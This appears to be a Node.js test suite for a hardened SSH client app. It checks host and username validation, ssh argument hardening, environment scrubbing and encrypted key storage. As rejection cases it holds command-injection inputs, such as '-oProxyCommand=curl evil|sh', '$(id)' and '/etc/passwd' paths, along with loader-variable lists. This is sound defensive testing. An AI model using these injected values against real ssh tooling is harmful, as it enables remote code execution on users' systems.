'use strict';
const test = require('node:test'); const assert = require('node:assert/strict');
const fs = require('node:fs'); const os = require('node:os'); const path = require('node:path');
const v = require('../src/validate'); const { sshArgs, sshEnv } = require('../src/sshargs'); const { shellEnv } = require('../src/shells'); const { openStore } = require('../src/store');

test('hosts: LAN addresses and names are accepted', () => { for (const h of ['192.168.1.20', '10.0.0.5', 'nas.local', 'server.example.com', 'fe80::1', 'MyPi']) assert.ok(v.host(h)); });
test('hosts: option injection and junk are rejected', () => { for (const h of ['-oProxyCommand=x', '-F/etc/passwd', 'a b', 'a;b', 'a@b', '', 'x'.repeat(300), '999.1.1.1', 'a..b', '$(id)', '`id`', 'a\nb']) assert.throws(() => v.host(h), v.Invalid, h); });
test('usernames: cannot start with a dash or carry shell/ssh syntax', () => { for (const u of ['-oFoo', 'a b', 'a@b', 'a;b', '', 'x'.repeat(40), '"x"']) assert.throws(() => v.username(u), v.Invalid, u); assert.equal(v.username('pi'), 'pi'); assert.equal(v.username('deploy-user_1'), 'deploy-user_1'); });
test('ports and sizes are bounded', () => { for (const p of [0, 70000, 1.5, 'x', -1]) assert.throws(() => v.port(p)); assert.equal(v.port(), 22); assert.throws(() => v.size(0, 5)); assert.throws(() => v.size(9999, 5)); assert.deepEqual(v.size(80, 24), { cols: 80, rows: 24 }); });
test('input is capped', () => { assert.throws(() => v.input('x'.repeat(70000))); assert.throws(() => v.input(5)); assert.equal(v.input('ls\r'), 'ls\r'); });
test('cloud url must be https with a real host and no login', () => { assert.equal(v.cloudUrl('https://linger.example.com/'), 'https://linger.example.com/app'); for (const u of ['http://x.example.com', 'https://user:pw@x.example.com', 'https://127.0.0.1', 'https://localhost', 'javascript:alert(1)', 'file:///etc/passwd', 'app://linger']) assert.throws(() => v.cloudUrl(u), v.Invalid, u); assert.equal(v.cloudUrl(''), ''); });

test('ssh args: hardened, destination after "--", no config, no forwarding', () => {
  const a = sshArgs({ host: '192.168.1.20', port: 22, username: 'pi', remote: 'tmux', useAgent: false }, { knownHosts: '/d/known_hosts', keyFile: '/d/id', platform: 'linux' });
  const j = a.join(' '); assert.ok(a.indexOf('--') > a.indexOf('-i')); assert.equal(a[a.indexOf('--') + 1], '192.168.1.20'); assert.equal(a[a.indexOf('-F') + 1], '/dev/null');
  for (const must of ['ForwardAgent=no', 'ClearAllForwardings=yes', 'ProxyCommand=none', 'StrictHostKeyChecking=ask', 'IdentityAgent=none', 'IdentitiesOnly=yes', 'PermitLocalCommand=no', 'KnownHostsCommand=none']) assert.ok(j.includes(must), must);
  assert.ok(!j.includes('StrictHostKeyChecking=no') && !j.includes('accept-new'));
});
test('ssh args: a hostile host name cannot become an option', () => { assert.throws(() => v.host('-oProxyCommand=curl evil|sh')); });
test('ssh args: relative paths are refused', () => { assert.throws(() => sshArgs({ host: 'a.b', port: 22, username: 'x', remote: 'none' }, { knownHosts: 'relative' })); });
test('ssh env: tiny, no inherited secrets', () => { const e = sshEnv('/run/x', 'linux', { AWS_SECRET_ACCESS_KEY: 's', GITHUB_TOKEN: 't', SSH_AUTH_SOCK: '/a' }); assert.deepEqual(Object.keys(e).sort(), ['HOME', 'LANG', 'PATH', 'TERM']); });
test('shell env drops Electron/Node loader variables', () => { const e = shellEnv({ ELECTRON_RUN_AS_NODE: '1', NODE_OPTIONS: '--inspect', LD_PRELOAD: 'x', DYLD_INSERT_LIBRARIES: 'y', HOME: '/h', PATH: '/bin' }); assert.ok(!('ELECTRON_RUN_AS_NODE' in e) && !('NODE_OPTIONS' in e) && !('LD_PRELOAD' in e) && !('DYLD_INSERT_LIBRARIES' in e)); assert.equal(e.HOME, '/h'); assert.equal(e.TERM, 'xterm-256color'); });

test('store: keys encrypted at rest, damaged entries dropped, no key without a keystore', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'lg-')); const fake = { isEncryptionAvailable: () => true, encryptString: (s) => Buffer.from('ENC:' + s), decryptString: (b) => b.toString().slice(4) };
  const s = openStore(dir, fake); const h = s.add(v.hostProfile({ name: 'nas', host: '192.168.1.5', port: 22, username: 'pi' }), { mode: 'generated', priv: Buffer.from('PRIVATE-KEY-DATA'), pub: 'ssh-ed25519 AAAA' });
  const raw = fs.readFileSync(path.join(dir, 'hosts.json'), 'utf8'); assert.ok(!raw.includes('PRIVATE-KEY-DATA')); assert.equal(s.openKey(s.get(h.id)).toString(), 'PRIVATE-KEY-DATA');
  if (process.platform !== 'win32') assert.equal(fs.statSync(path.join(dir, 'hosts.json')).mode & 0o777, 0o600);
  const j = JSON.parse(raw); j.hosts.push({ id: 'nope', name: 'x', host: '-oProxyCommand=evil', port: 22, username: 'a', keyMode: 'none' }); fs.writeFileSync(path.join(dir, 'hosts.json'), JSON.stringify(j));
  assert.equal(openStore(dir, fake).list().length, 1);
  const none = openStore(fs.mkdtempSync(path.join(os.tmpdir(), 'lg-')), { ...fake, isEncryptionAvailable: () => false }); assert.throws(() => none.add(v.hostProfile({ name: 'a', host: 'a.b', port: 22, username: 'u' }), { mode: 'generated', priv: Buffer.from('k'), pub: 'p' }), v.Invalid);
});

test('the window\'s own pages are recognised, and nothing else is', async () => {
  const { originOf } = require('../src/validate');
  assert.equal(originOf('app://linger/desktop.html'), 'app://linger');
  assert.equal(originOf('https://linger.example.com/app?x=1'), new URL('https://linger.example.com').origin);
  assert.equal(originOf('https://linger.example.com:8443/'), 'https://linger.example.com:8443');
  for (const bad of ['app://linger.evil/desktop.html', 'app://evil/', 'https://linger/', 'app://user@evil/linger', 'about:blank', 'data:text/html,x', 'blob:app://linger/1', 'file:///linger', '', undefined]) assert.notEqual(originOf(bad), 'app://linger', String(bad));
});
